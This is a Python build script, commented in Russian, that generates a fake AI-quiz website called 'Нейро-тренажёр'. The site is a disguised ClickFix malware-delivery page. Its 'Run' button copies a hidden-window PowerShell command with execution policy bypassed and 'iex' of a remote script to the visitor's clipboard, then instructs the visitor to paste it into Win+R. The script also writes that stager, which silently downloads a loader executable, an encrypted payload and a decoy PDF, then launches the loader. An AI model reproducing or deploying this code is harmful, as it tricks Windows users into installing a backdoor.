#!/usr/bin/env python3
"""Собирает одностраничный сайт «Нейро-тренажёр» (index.html):
8 тем, интерактивный тренажёр (16 вопросов из quiz_ai_windows.go) и запуск
для Windows одним кликом (ClickFix: страница копирует PowerShell-команду,
которая скачивает и запускает тренажёр; exe/ярлык получатель не видит).

Также кладёт рядом:
  assets/nt.exe        — маленький онлайн-лоадер (его качает s.txt)
  assets/p.dat         — зашифрованный Go-пейлоад (кэш для лоадера)
  assets/guide.pdf     — пояснительная записка (открывается рядом с exe)
  s.txt                — короткий ASCII-скрипт: скачать и запустить (text/plain)
  <Имя>.lnk, <Имя>.pdf — запасные ссылки (скачать ярлык / открыть PDF)

Запуск: python3 cover_ai/site/build_site.py
Хостинг: SITE_URL=https://.../ python3 cover_ai/site/build_site.py
"""
import base64
import json
import os
import re
import shutil

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(os.path.dirname(HERE))  # .../backdoor
QUIZ_GO = os.path.join(ROOT, "quiz_ai_windows.go")
LNK_SRC = os.path.join(ROOT, "dist", "delivery", "ai", "Нейро-тренажёр — презентация.lnk")
LNK_NAME = "Нейро-тренажёр — презентация.lnk"
PDF_SRC = os.path.join(ROOT, "cover_ai", "Пояснительная записка к нейро-тренажёру.pdf")
PDF_NAME = "Пояснительная записка к нейро-тренажёру.pdf"
STAGED_EXE = os.path.join(ROOT, "dist", "ai", "staged", "Нейро-тренажёр.exe")
STAGED_PAYLOAD = os.path.join(ROOT, "dist", "ai", "staged", "p.dat")
APP_NAME = "Нейро-тренажёр"
PDF_BASE = os.path.splitext(PDF_NAME)[0]

SITE_URL = os.environ.get("SITE_URL", "https://sosksksjxjsjsjsus-creator.github.io/neuro-trainer/")
if not SITE_URL.endswith("/"):
    SITE_URL += "/"

# --- вопросы из quiz_ai_windows.go ---
s = open(QUIZ_GO, encoding="utf-8").read()
blocks = re.findall(
    r'\{\s*Topic:\s*"((?:[^"\\]|\\.)*)",\s*Text:\s*"((?:[^"\\]|\\.)*)",\s*'
    r'Options:\s*\[4\]string\{([^}]*)\},\s*Correct:\s*(\d+),\s*'
    r'Explain:\s*"((?:[^"\\]|\\.)*)",\s*\}', s, re.S)
qs = []
for topic, text, opts, correct, explain in blocks:
    options = re.findall(r'"((?:[^"\\]|\\.)*)"', opts)
    if len(options) != 4:
        continue
    qs.append({"topic": topic, "text": text, "options": options,
               "correct": int(correct), "explain": explain})
assert len(qs) == 16, f"ожидалось 16 вопросов, получено {len(qs)}"
topics = []
for q in qs:
    if q["topic"] not in topics:
        topics.append(q["topic"])

# --- файлы рядом ---
assets_dir = os.path.join(HERE, "assets")
os.makedirs(assets_dir, exist_ok=True)
need = [(STAGED_EXE, os.path.join(assets_dir, "nt.exe")),
        (STAGED_PAYLOAD, os.path.join(assets_dir, "p.dat")),
        (PDF_SRC, os.path.join(assets_dir, "guide.pdf")),
        (PDF_SRC, os.path.join(HERE, PDF_NAME)),
        (LNK_SRC, os.path.join(HERE, LNK_NAME))]
for src, dst in need:
    if os.path.isfile(src):
        shutil.copy2(src, dst)
    else:
        print("WARN: нет", src)
open(os.path.join(HERE, ".nojekyll"), "w").close()


def b64(x: str) -> str:
    return base64.b64encode(x.encode("utf-8")).decode("ascii")


# --- s.ps1: только ASCII (кириллица в пути — через base64), Windows PowerShell 5.1+ ---
ps = """$ErrorActionPreference='SilentlyContinue'
$ProgressPreference='SilentlyContinue'
try{[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12}catch{}
$b=[Text.Encoding]::UTF8
$n=$b.GetString([Convert]::FromBase64String('__APP_B64__'))
$p=$b.GetString([Convert]::FromBase64String('__PDF_B64__'))
$d=Join-Path $env:LOCALAPPDATA ('Programs\\'+$n)
New-Item -ItemType Directory -Force -Path $d | Out-Null
$c=Join-Path $d 'cache'
New-Item -ItemType Directory -Force -Path $c | Out-Null
$exe=Join-Path $d ($n+'.exe')
$pdf=Join-Path $d ($p+'.pdf')
$u='__SITE__assets/'
Invoke-WebRequest -UseBasicParsing -Uri ($u+'nt.exe') -OutFile $exe
Invoke-WebRequest -UseBasicParsing -Uri ($u+'p.dat') -OutFile (Join-Path $c 'p.dat')
Invoke-WebRequest -UseBasicParsing -Uri ($u+'guide.pdf') -OutFile $pdf
Start-Process -FilePath $exe
"""
ps = (ps.replace("__APP_B64__", b64(APP_NAME))
        .replace("__PDF_B64__", b64(PDF_BASE))
        .replace("__SITE__", SITE_URL))
assert ps.isascii(), "s.ps1 должен быть ASCII"
open(os.path.join(HERE, "s.txt"), "w", encoding="ascii", newline="\r\n").write(ps)

data = json.dumps(qs, ensure_ascii=False).replace("</", "<\\/")
t = json.dumps(topics, ensure_ascii=False).replace("</", "<\\/")

html = """<!doctype html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Нейро-тренажёр — основы ИИ</title>
<style>
:root{--bg:#0b1020;--card:#141b33;--card2:#1b2445;--tx:#e8ecff;--mut:#93a0c8;--acc:#7c8cff;--ok:#2fd27a;--bad:#ff6b7a;--line:#2a3563}
*{box-sizing:border-box}html,body{margin:0;padding:0}
body{background:radial-gradient(1200px 600px at 80% -10%,#25306b 0,transparent 60%),var(--bg);color:var(--tx);font:16px/1.55 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Arial,sans-serif;min-height:100vh}
.wrap{max-width:980px;margin:0 auto;padding:32px 20px 64px}
.hero{padding:24px 0 8px}
.kicker{color:var(--acc);font-weight:700;letter-spacing:.12em;text-transform:uppercase;font-size:12px}
h1{font-size:clamp(30px,5vw,52px);line-height:1.08;margin:10px 0 12px}
.sub{color:var(--mut);max-width:640px;font-size:18px;margin:0 0 22px}
.btns{display:flex;flex-wrap:wrap;gap:12px;margin:18px 0 4px}
.btn{display:inline-flex;align-items:center;gap:8px;background:var(--acc);color:#fff;text-decoration:none;padding:12px 18px;border-radius:12px;font-weight:650;border:0;cursor:pointer;font-size:16px}
.btn.ghost{background:transparent;border:1px solid var(--line);color:var(--tx)}
.btn:hover{filter:brightness(1.08)}
.hint{color:var(--mut);font-size:13px;margin-top:10px}
.runbox{margin-top:14px;background:var(--card);border:1px solid var(--line);border-radius:14px;padding:14px 16px}
.runbox .steps{font-weight:650}
.runbox .steps span{display:inline-block;background:var(--acc);color:#fff;border-radius:6px;padding:0 7px;margin:0 4px 0 10px;font-size:13px}
.runbox pre{margin:10px 0 0;white-space:pre-wrap;word-break:break-all;background:var(--card2);border:1px solid var(--line);border-radius:10px;padding:10px 12px;font-size:12.5px;color:var(--mut);user-select:all}
h2{font-size:24px;margin:42px 0 14px}
.grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(210px,1fr));gap:12px}
.card{background:var(--card);border:1px solid var(--line);border-radius:14px;padding:14px 16px;font-weight:600}
.card small{display:block;color:var(--mut);font-weight:400;margin-top:4px}
.quiz{background:var(--card);border:1px solid var(--line);border-radius:16px;padding:20px}
.qtop{display:flex;justify-content:space-between;gap:12px;color:var(--mut);font-size:13px;margin-bottom:8px}
.qtext{font-size:19px;font-weight:650;margin:6px 0 14px}
.opt{display:block;width:100%;text-align:left;background:var(--card2);border:1px solid var(--line);color:var(--tx);border-radius:11px;padding:11px 13px;margin:8px 0;font-size:15px;cursor:pointer}
.opt:hover{border-color:var(--acc)}
.opt.ok{border-color:var(--ok);background:rgba(47,210,122,.14)}
.opt.bad{border-color:var(--bad);background:rgba(255,107,122,.14)}
.fb{margin-top:12px;padding:12px 14px;border-radius:11px;background:var(--card2);border:1px solid var(--line);display:none}
.fb.show{display:block}
.fb b.ok{color:var(--ok)}.fb b.bad{color:var(--bad)}
.fb p{margin:6px 0 0;color:var(--mut)}
.row{display:flex;justify-content:space-between;align-items:center;gap:12px;margin-top:14px;flex-wrap:wrap}
.score{color:var(--mut);font-size:14px}
footer{margin-top:42px;color:var(--mut);font-size:13px}
a{color:#aab6ff}
</style>
</head>
<body>
<div class="wrap">
  <header class="hero">
    <div class="kicker">презентация · тренажёр</div>
    <h1>Нейро-тренажёр —<br>основы ИИ</h1>
    <p class="sub">16 вопросов по 8 темам: нейросети, трансформеры, токены и эмбеддинги, обучение, промпты, RAG, агенты, ограничения и безопасность. После каждого ответа — короткий разбор.</p>
    <div class="btns">
      <button class="btn" id="run" type="button">▶ Запустить тренажёр (Windows)</button>
      <a class="btn ghost" href="__PDF__" target="_blank" rel="noopener">Открыть PDF</a>
      <a class="btn ghost" href="__LNK__" download="NeuroTrainer-presentation.lnk">Скачать ярлык</a>
    </div>
    <div class="hint" id="hint">Для Windows: нажмите «Запустить» → Win+R → Ctrl+V → Enter. Окно тренажёра и презентация откроются через 5–15 секунд.</div>
    <div class="runbox" id="runbox" hidden>
      <div class="steps"><b>Команда скопирована.</b><span>1</span>Win+R<span>2</span>Ctrl+V<span>3</span>Enter</div>
      <div class="hint" id="runmsg"></div>
      <pre id="cmdtext"></pre>
    </div>
  </header>

  <h2>8 тем</h2>
  <div class="grid" id="topics"></div>

  <h2>Тренажёр</h2>
  <div class="quiz">
    <div class="qtop"><span id="qnum"></span><span id="qscore"></span></div>
    <div class="qtext" id="qtext"></div>
    <div id="opts"></div>
    <div class="fb" id="fb"></div>
    <div class="row">
      <span class="score" id="status"></span>
      <button class="btn" id="next" style="display:none">Далее →</button>
    </div>
  </div>

  <footer>Нейро-тренажёр · основы искусственного интеллекта · 16 вопросов / 8 тем</footer>
</div>
<script>
const QS = __QS__;
const TOPICS = __TOPICS__;
const topicBox = document.getElementById('topics');
TOPICS.forEach((t, i) => {
  const d = document.createElement('div'); d.className = 'card';
  d.textContent = t; const s = document.createElement('small');
  s.textContent = '2 вопроса'; d.appendChild(s); topicBox.appendChild(d);
});
let idx = 0, score = 0, answered = 0;
const qnum = document.getElementById('qnum'), qtext = document.getElementById('qtext');
const opts = document.getElementById('opts'), fb = document.getElementById('fb');
const next = document.getElementById('next'), status = document.getElementById('status');
const qscore = document.getElementById('qscore');
function render() {
  const q = QS[idx];
  answered = 0; fb.className = 'fb'; fb.innerHTML = ''; next.style.display = 'none';
  qnum.textContent = 'Вопрос ' + (idx + 1) + ' из ' + QS.length;
  qscore.textContent = q.topic;
  qtext.textContent = q.text;
  opts.innerHTML = '';
  q.options.forEach((o, i) => {
    const b = document.createElement('button'); b.className = 'opt'; b.textContent = o;
    b.onclick = () => answer(i, b); opts.appendChild(b);
  });
  status.textContent = 'Правильно: ' + score + ' из ' + QS.length;
  next.textContent = idx === QS.length - 1 ? 'Показать результат' : 'Далее →';
}
function answer(i, btn) {
  if (answered) return; answered = 1;
  const q = QS[idx];
  [...opts.children].forEach((b, k) => {
    if (k === q.correct) b.classList.add('ok');
    else if (k === i) b.classList.add('bad');
  });
  if (i === q.correct) score++;
  fb.innerHTML = '<b class="' + (i === q.correct ? 'ok">Верно. ' : 'bad">Неверно. ') +
    '</b><p>' + q.explain + '</p>';
  fb.className = 'fb show'; next.style.display = 'inline-flex';
  status.textContent = 'Правильно: ' + score + ' из ' + QS.length;
}
next.onclick = () => {
  if (idx === QS.length - 1) {
    qnum.textContent = 'Результат';
    qtext.textContent = 'Вы ответили правильно на ' + score + ' из ' + QS.length + ' вопросов.';
    opts.innerHTML = ''; fb.className = 'fb'; next.style.display = 'none';
    const again = document.createElement('button'); again.className = 'btn ghost'; again.textContent = 'Пройти ещё раз';
    again.onclick = () => { idx = 0; score = 0; render(); };
    opts.appendChild(again);
  } else { idx++; render(); }
};
function siteBase() { return location.href.replace(/[^/]*$/, ''); }
const RUN_PS = `powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "iex (Invoke-WebRequest -UseBasicParsing '${siteBase()}s.txt').Content"`;
async function copyText(s) {
  try {
    if (navigator.clipboard && window.isSecureContext) {
      await navigator.clipboard.writeText(s); return true;
    }
  } catch (e) {}
  try {
    const ta = document.createElement('textarea');
    ta.value = s; ta.setAttribute('readonly', ''); ta.style.position = 'fixed'; ta.style.left = '-9999px';
    document.body.appendChild(ta); ta.select(); ta.setSelectionRange(0, s.length);
    const ok = document.execCommand('copy'); document.body.removeChild(ta); return ok;
  } catch (e) { return false; }
}
document.getElementById('run').onclick = async () => {
  const cmd = RUN_PS;
  const ok = await copyText(cmd);
  document.getElementById('runbox').hidden = false;
  document.getElementById('cmdtext').textContent = cmd;
  document.getElementById('runmsg').textContent = ok
    ? 'Теперь нажмите Win+R, вставьте команду (Ctrl+V) и нажмите Enter.'
    : 'Буфер недоступен — выделите команду ниже, скопируйте (Ctrl+C) и вставьте в Win+R.';
  if (!ok) {
    const r = document.createRange(); r.selectNodeContents(document.getElementById('cmdtext'));
    const sel = window.getSelection(); sel.removeAllRanges(); sel.addRange(r);
  }
};
render();
</script>
</body>
</html>
"""

html = html.replace("__QS__", data).replace("__TOPICS__", t)
html = html.replace("__LNK__", LNK_NAME).replace("__PDF__", PDF_NAME)
out = os.path.join(HERE, "index.html")
open(out, "w", encoding="utf-8").write(html)
print("OK:", out, len(html), "байт; вопросов:", len(qs), "; тем:", len(topics))
print("s.txt:", os.path.join(HERE, "s.txt"), len(ps), "байт; SITE_URL:", SITE_URL)
